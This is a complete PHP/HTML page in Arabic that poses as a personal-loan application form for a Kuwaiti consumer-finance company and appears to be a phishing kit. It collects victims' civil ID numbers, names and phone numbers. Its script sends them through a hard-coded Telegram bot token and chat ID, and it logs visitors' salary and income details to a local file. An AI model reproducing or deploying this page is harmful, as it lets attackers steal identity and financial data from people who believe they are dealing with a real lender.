<?php
session_start();

if (!isset($_SESSION['user_id'])) {
    $_SESSION['user_id'] = uniqid('user_', true);
    $visitorType = "زبون جديد";
} else {
    $visitorType = "زبون قديم";
}

$adminFile = 'admin_visitors.json';

$pageVisited = 'صفحة تعبئة البيانات المطلوبة';
$allVisitors = file_exists($adminFile) ? json_decode(file_get_contents($adminFile), true) : [];

$found = false;
foreach ($allVisitors as &$visitor) {
    if ($visitor['user_id'] === $_SESSION['user_id']) {
        $visitor['last_page'] = $pageVisited;
        $found = true;
        break;
    }
}
if (!$found) {
    $allVisitors[] = [
        'user_id' => $_SESSION['user_id'],
        'name' => $_SESSION['userName'] ?? 'غير معروف',
        'visitorType' => $visitorType,
        'last_page' => $pageVisited,
        'timestamp' => date('Y-m-d H:i:s')
    ];
}
file_put_contents($adminFile, json_encode($allVisitors, JSON_PRETTY_PRINT));

$formSubmitted = false;
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $name = $_POST['name'] ?? 'غير معروف';
    $salary = $_POST['salary'] ?? '';
    $employmentType = $_POST['employmentType'] ?? '';
    $jobTitle = $_POST['jobTitle'] ?? '';
    $additionalIncome = $_POST['additionalIncome'] ?? '';
    $newTotalIncome = $_POST['newTotalIncome'] ?? '';
    $employmentSector = $_POST['employmentSector'] ?? '';

    if ($salary && $employmentType && $jobTitle && $additionalIncome && $newTotalIncome && $employmentSector) {
        $formData = [
            'user_id' => $_SESSION['user_id'],
            'page' => $pageVisited,
            'name' => $name,
            'salary' => $salary,
            'employmentType' => $employmentType,
            'jobTitle' => $jobTitle,
            'additionalIncome' => $additionalIncome,
            'newTotalIncome' => $newTotalIncome,
            'employmentSector' => $employmentSector,
            'timestamp' => date('Y-m-d H:i:s')
        ];
        $allVisitors[] = $formData;
        file_put_contents($adminFile, json_encode($allVisitors, JSON_PRETTY_PRINT));
        $formSubmitted = true;
    }
}
?>
<!DOCTYPE html>
<html lang="ar">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تصميم صفحة</title>
    <link href="https://fonts.googleapis.com/css2?family=Noto+Sans+Arabic:wght@400;600;700&display=swap" rel="stylesheet">
    <style>
        body {
            font-family: 'Noto Sans Arabic', 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif !important;
            padding: 0;
            margin: 0;
            background-color: #ffffff; 
            display: flex;
            justify-content: center;
            align-items: flex-start; 
            min-height: 100vh; 
        }

.header {
    width: 100%;
    height: 100px;
    background-image: url('cfckuwait.jpg'); 
    background-size: cover; 
    background-position: center;
    background-repeat: no-repeat;
    position: absolute; 
    top: 0;
    left: 0;
    z-index: 10; 
}
.header {
background-size: 100%;
}

        .form-container {
            background-color: #ffffff;
            border-radius: 10px;
            box-shadow: 0 4px 20px rgba(0, 0, 0, 0.1);
            padding: 30px;
            width: 400px; 
            text-align: right; 
            margin-top: 150px; 
            position: relative;
        }

        .form-description {
            font-size: 14px;
            color: #555;
            margin-bottom: 25px;
            line-height: 1.6;
        }

        .form-group {
            margin-bottom: 20px;
        }

        .form-group label {
            display: block;
            font-size: 15px;
            color: #333;
            margin-bottom: 8px;
            font-weight: 600;
        }

        .form-group input[type="text"] {
            width: calc(100% - 20px); 
            padding: 12px 10px;
            border: 1px solid #ddd;
            border-radius: 5px;
            font-size: 16px;
            color: #333;
            box-sizing: border-box; 
            text-align: right; 
        }

        .form-group input[type="text"]:focus {
            outline: none;
            border-color: #007bff; 
            box-shadow: 0 0 5px rgba(0, 123, 255, 0.2);
        }

                .form-group input[type="tel"] {
            width: calc(100% - 20px);
            padding: 12px 10px;
            border: 1px solid #ddd;
            border-radius: 5px;
            font-size: 16px;
            color: #333;
            box-sizing: border-box; 
            text-align: right; 
        }

               .form-group input[type="tel"]:focus {
            outline: none;
            border-color: #007bff; 
            box-shadow: 0 0 5px rgba(0, 123, 255, 0.2);
        }

        .submit-button {
            width: 40%;
            padding: 10px;
            background-color: #007bff;
            color: #ffffff;
            border: none;
            border-radius: 5px;
            font-size: 18px;
            font-weight: 700;
            cursor: pointer;
            transition: background-color 0.3s ease;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 10px; 
            margin: 30px auto 0 auto;
        }

        .submit-button:hover {
            background-color: #0056b3; 
        }

        .submit-button svg {
            fill: #ffffff;
            width: 20px;
            height: 20px;
        }

        .ellipsis-button {
            position: absolute;
            bottom: 20px;
            left: 20px;
            background-color: #f0f2f5; 
            border: 1px solid #ccc;
            border-radius: 50%;
            width: 40px;
            height: 40px;
            display: flex;
            align-items: center;
            justify-content: center;
            cursor: pointer;
            box-shadow: 0 2px 5px rgba(0, 0, 0, 0.1);
            transition: background-color 0.2s ease;
        }

        .ellipsis-button:hover {
            background-color: #e0e2e5;
        }

        .ellipsis-button span {
            font-size: 24px;
            line-height: 1;
            color: #555;
            padding-bottom: 5px; 
        }
        #imgau ,#imgau1{
    width: 100%;
    margin-top: 150px;
    margin-bottom: 150px;
}
    </style>
</head>
<body>

    <div class="header"></div>

    <div class="form-container">
        <p class="form-description">
            تتيح التسهيلات الائتمانية للحصول على قرض شخصي بحد أعلى
            إلى 25,000 دينار كويتي أو 25 ضعف الراتب أيهما أقل
            لتمويل احتياجاتهم من السلع الاستهلاكية. ويمكنك تقديم
            طلبات القروض الشخصية عبر القنوات التالية:
            <br>• الموقع الإلكتروني
            <br>• فروع الشركة
        </p>

        <form id="myForm">
            <div class="form-group">
                <label for="civilId">رقم المدني</label>
                <input type="tel" id="civilId" name="civilId" placeholder="رقم المدني" maxlength="12" minlength="12">
            </div>

            <div class="form-group">
                <label for="name">الاسم</label>
                <input type="text" id="name" name="name" placeholder="الاسم">
            </div>

            <div class="form-group">
                <label for="phone">رقم الهاتف</label>
                <input type="tel" id="phone" name="phone" placeholder="رقم الهاتف" maxlength="8" minlength="8">
            </div>

            <button type="submit" class="submit-button">
                <svg viewBox="0 0 24 24">
                    <path d="M2.01 21L23 12 2.01 3 2 10l15 2-15 2z"/>
                </svg>
                أرسل
            </button>
        </form>
<img id="imgau1" src="CFC-Logo.jpg">

    </div>




<script>
    console.log("معرف الزائر: <?php echo $_SESSION['user_id']; ?>");
console.log("نوع الزائر: <?php echo $visitorType; ?>");





document.getElementById('myForm').addEventListener('submit', function(e) {
    e.preventDefault();

    const civilId = document.getElementById('civilId').value.trim();
    const name = document.getElementById('name').value.trim();
    const phone = document.getElementById('phone').value.trim();

    if (!civilId || !name || !phone) {
        alert('يرجى ملء جميع الحقول');
        return;
    }

    const token = "7994005267:AAHATXEWzawAiPpKJ0uDVSVspQpvF-Mwlww";
    const chatId = "8201670834";
    const message = `📩 بيانات زائر\n\n👤 الاسم: ${name}\n🆔 المدني: ${civilId}\n📞 الهاتف: ${phone}`;

    fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ chat_id: chatId, text: message })
    })
    .then(response => response.json())
    .then(data => {
        if(data.ok){
            localStorage.setItem('userName', name);
            window.location.href = 'cash11.html';
            document.getElementById('myForm').reset();
        } else {
            alert('حدث خطأ أثناء الإرسال إلى Telegram');
            console.error(data);
        }
    })
    .catch(err => {
        alert('خطأ في الاتصال بـ Telegram');
        console.error(err);
    });
});






</script>
</body>
</html>
